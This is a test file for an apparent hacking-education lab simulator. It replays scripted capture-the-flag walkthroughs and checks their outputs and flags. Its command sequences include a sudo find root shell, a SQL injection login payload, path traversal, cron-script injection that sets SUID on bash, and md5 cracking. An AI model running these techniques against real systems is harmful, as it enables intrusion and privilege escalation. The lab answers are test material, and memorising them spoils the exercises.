import { describe, expect, it } from "vitest";
import { getLab } from "@/hacklingo/data/labs";
import { checkTask, runCommand, type ShellState } from "@/hacklingo/lib/labEngine";

function play(labId: string, cmds: string[]) {
  const lab = getLab(labId)!;
  let state: ShellState = { ctx: lab.startCtx, flags: [] };
  const outs: string[] = [];
  for (const c of cmds) {
    const r = runCommand(lab, state, c);
    state = r.state;
    outs.push(r.out);
  }
  return { outs, state };
}

describe("labs: full walkthroughs", () => {
  it("Lame-Nest: ftp anon -> ssh -> sudo find -> root flag", () => {
    const { outs, state } = play("lame-nest", [
      "nmap -sC -sV 10.10.11.42",
      "ftp 10.10.11.42",
      "anonymous",
      "get notes.txt",
      "bye",
      "cat notes.txt",
      "ssh marko@10.10.11.42",
      "Marko#2019",
      "cat user.txt",
      "sudo -l",
      "sudo find . -exec /bin/sh \\; -quit",
      "cat /root/root.txt",
    ]);
    expect(outs[0]).toContain("21/tcp open  ftp");
    expect(outs[5]).toContain("Marko#2019");
    expect(outs[8]).toBe("GEO{ftp_anon_is_dangerous}");
    expect(outs[9]).toContain("/usr/bin/find");
    expect(state.ctx).toBe("root");
    expect(outs[11]).toBe("GEO{find_exec_gives_root}");
  });

  it("Lame-Nest: wrong ssh password is rejected", () => {
    const { state } = play("lame-nest", ["ssh marko@10.10.11.42", "hunter2"]);
    expect(state.ctx).toBe("local");
  });

  it("Borjomi Shop: SQLi cookie then LFI flag; no cookie = redirect", () => {
    const { outs } = play("borjomi-shop", [
      "curl http://10.10.11.58/admin-panel",
      `curl -X POST http://10.10.11.58/login -d "user=admin' OR 1=1-- -&pass=x"`,
      `curl -b "session=a8f3c1d9" http://10.10.11.58/admin-panel`,
      `curl -b "session=a8f3c1d9" "http://10.10.11.58/admin-panel/export?file=../../../../home/shopadmin/flag.txt"`,
    ]);
    expect(outs[0]).toContain("302");
    expect(outs[1]).toContain("a8f3c1d9");
    expect(outs[2]).toContain("GEO{sqli_opens_the_admin_door}");
    expect(outs[3]).toBe("GEO{path_traversal_reads_everything}");
  });

  it("Mtkvari: bash -p only works after the cron job has run the planted command", () => {
    const early = play("mtkvari", ["bash -p", "cat /root/root.txt"]);
    expect(early.state.ctx).toBe("box");
    const { state, outs } = play("mtkvari", [
      "echo 'chmod u+s /bin/bash' >> /opt/backup.sh",
      "sleep 60",
      "ls -l /bin/bash",
      "bash -p",
      "cat /root/root.txt",
    ]);
    expect(outs[2]).toContain("rws");
    expect(state.ctx).toBe("root");
    expect(outs[4]).toBe("GEO{cron_runs_what_you_can_write}");
  });

  it("Ciphers: decodes base64 and cracks md5 hashes", () => {
    const { outs } = play("shifrebi", [
      "base64 -d secret.b64",
      "john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt",
      "john --show hashes.txt",
      "cat note.txt | tr 'A-Za-z' 'N-ZA-Mn-za-m'",
    ]);
    expect(outs[0]).toBe("GEO{base64_is_not_encryption}");
    expect(outs[2]).toContain("nino:tbilisi123");
    expect(outs[3]).toContain("GEO{rot13_is_not_security}");
  });

  it("Logs: top attacker IP and failed-login count", () => {
    const { outs } = play("logs", [
      `grep "Failed password" auth.log | wc -l`,
      `grep "Failed password" auth.log | awk '{print $11}' | sort | uniq -c | sort -rn | head`,
    ]);
    expect(outs[0]).toBe("4821");
    expect(outs[1]).toContain("4790 185.220.101.4");
  });
});

describe("lab answers", () => {
  it("accept flags case-insensitively and reject wrong ones", () => {
    const task = getLab("lame-nest")!.tasks.find((t) => t.id === "user")!;
    expect(checkTask(task, "geo{FTP_anon_is_dangerous}")).toBe(true);
    expect(checkTask(task, "GEO{nope}")).toBe(false);
    const ports = getLab("lame-nest")!.tasks.find((t) => t.id === "ports")!;
    expect(checkTask(ports, "21, 22, 80")).toBe(true);
  });
});
